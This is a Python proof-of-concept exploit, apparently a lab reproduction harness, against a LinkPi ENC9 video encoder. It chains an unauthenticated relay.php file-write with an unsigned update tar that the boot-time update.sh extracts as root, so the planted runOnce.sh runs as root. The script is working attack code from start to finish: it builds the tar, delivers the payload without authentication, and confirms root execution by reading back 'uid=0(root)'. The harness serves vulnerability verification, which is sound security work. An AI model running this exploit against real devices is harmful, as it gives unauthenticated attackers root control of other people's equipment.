#!/usr/bin/env python3
"""VULN-update-unsigned-tar-runonce-rce - LinkPi ENC9 20260930: unauthenticated
write of an unsigned update tar into /link/update + boot-time update.sh extraction
as root -> runOnce.sh executed -> root command execution.

Chain (through the nginx front-end on port 80, no authentication):

  1. POST /link/relay.php  {"url":"conf/saveConfigFile",
                            "data":{"path":"update/payload.tar","data":"<tar as JSON string>"}}
       -> Link\\Ctx\\Conf::saveConfigFile(): file_put_contents("/link/update/payload.tar", $data)
       (relay.php is the unauthenticated dispatcher of CVE-2026-155911).
     The tar is carried through JSON with \\u0000 escapes; PHP strings are binary
     safe, so file_put_contents writes the exact tar bytes.

  2. Boot: /link/shell/init.sh line 5 runs `/link/shell/update.sh` (mode=update).
     update.sh:
         if [ ! -z "$(ls -A /link/update)" ]; then
           mv /link/update/* /link/update/update.tar
           need_upt=true
         ...
         tar -xof /link/update/update.tar -C /        # as root, NO signature check
         ...
         if [ -f "/link/shell/runOnce.sh" ]; then
           chmod 777 /link/shell/runOnce.sh
           /link/shell/runOnce.sh
           rm /link/shell/runOnce.sh
         fi

     The tar contains `link/shell/runOnce.sh` (mode 0777), so it is extracted to
     `/link/shell/runOnce.sh` by root and then executed by update.sh itself.

  3. Readback: GET /config/<probe>  (nginx /config/ -> /link/config/, unauthenticated)
     -> "uid=0(root) gid=0(root) groups=0(root)" plus the run nonce.

Trigger timing: update.sh runs at boot (init.sh line 5).  In the lab container it is
started by a one-line in-container watcher as soon as /link/update is non-empty
(docker exec ... sh /link/shell/update.sh); that is the equivalent of the boot step.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import io
import json
import os
import re
import secrets
import socket
import sys
import tarfile
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_save(base, path, content):
    payload = json.dumps({"url": "conf/saveConfigFile",
                          "data": {"path": path, "data": content}},
                         ensure_ascii=True)
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def decode_addr(a):
    ip_hex, port_hex = a.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def established_http_peers(proc_tcp_text, local_port=80):
    peers = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_addr(f[1])
            rip, rport = decode_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            peers.append((lip, lport, rip, rport))
    return peers


class HoldConn:
    """Keep one HTTP keep-alive connection to nginx open while the injected
    `cat /proc/net/tcp` runs, so the snapshot contains an ESTABLISHED :80
    connection from the non-loopback Docker port-forward client."""

    def __init__(self, host, port):
        self.sock = None
        try:
            s = socket.create_connection((host, port), timeout=5)
            s.sendall(("GET /dashboard.php HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
                       % host).encode())
            s.settimeout(3)
            try:
                s.recv(512)
            except Exception:
                pass
            self.sock = s
        except Exception:
            self.sock = None

    def close(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


def build_tar(script_text):
    """Build a USTAR tar containing link/shell/runOnce.sh (0777).  The bytes must
    stay 7-bit ASCII so the tar can travel inside a JSON string (\\u0000 for NUL)."""
    content = script_text.encode("ascii")
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        ti = tarfile.TarInfo("link/shell/runOnce.sh")
        ti.mode = 0o777
        ti.size = len(content)
        tf.addfile(ti, io.BytesIO(content))
    raw = buf.getvalue()
    return raw


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "upd_%s.txt" % secrets.token_hex(4)
    srcprobe = "upd_src_%s.txt" % secrets.token_hex(4)
    checks = Checks()
    evidence_parts = []

    hold = HoldConn(host, port)

    # 1. control: UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe absent
    st, _, _ = http_request(base + "/config/" + probe)
    checks.add("control: GET /config/%s -> 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. build the update tar: link/shell/runOnce.sh writes the probe as root
    script = ("#!/bin/sh\n"
              "id > /link/config/%s\n"
              "cat /proc/net/tcp > /link/config/%s\n"
              "echo nonce=%s >> /link/config/%s\n") % (probe, srcprobe, nonce(), probe)
    raw = build_tar(script)
    tar_str = raw.decode("ascii")
    checks.add("tar: built USTAR with link/shell/runOnce.sh (mode 0777), %d bytes, ASCII/JSON-safe" % len(raw),
               len(raw) > 0 and len(raw) % 512 == 0, "%d bytes" % len(raw))

    # 4. trigger: write the tar into /link/update via unauth relay saveConfigFile
    st, _, body = relay_save(base, "update/payload.tar", tar_str)
    checks.add("trigger: POST /link/relay.php conf/saveConfigFile writes /link/update/payload.tar",
               st == 200 and "OK" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 5. verify: the boot-order watcher starts update.sh -> mv -> tar -xof -C / -> runOnce.sh
    ok, body = False, ""
    st = 0
    deadline = time.time() + 30
    while time.time() < deadline:
        st, _, body = http_request(base + "/config/" + probe)
        # the injected script appends the nonce line *after* writing `id`;
        # wait for the finished file so the nonce check cannot race it
        if st == 200 and "uid=0(root)" in body and ("nonce=%s" % nonce()) in body:
            ok = True
            break
        time.sleep(0.3)
    checks.add(("verify: GET /config/%s -> uid=0(root) (update.sh tar extraction + runOnce.sh)" % probe),
               ok, "HTTP %s body=%r" % (st, (body.strip()[:120] if body else "")))
    checks.add("nonce: probe output carries the run nonce", ("nonce=%s" % nonce()) in body and bool(nonce()),
               "nonce=%s" % (nonce() or "<unset>"))
    if ok:
        evidence_parts.append("GET /config/%s -> %r" % (probe, body.strip()[:60]))

    # 6. source-address evidence from the same injected command
    st, body = 0, ""
    src_deadline = time.time() + 10
    while time.time() < src_deadline:
        st, _, body = http_request(base + "/config/" + srcprobe)
        if st == 200 and body.strip():
            break
        time.sleep(0.3)
    peers = established_http_peers(body) if st == 200 else []
    nonloop = [p for p in peers if p[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer",
               bool(nonloop), "peers=%r" % (peers[:3],))
    if nonloop:
        evidence_parts.append("container-side source %s" % nonloop[0][2])

    hold.close()

    # 7. control: web tier unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command execution via update.sh tar extraction")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
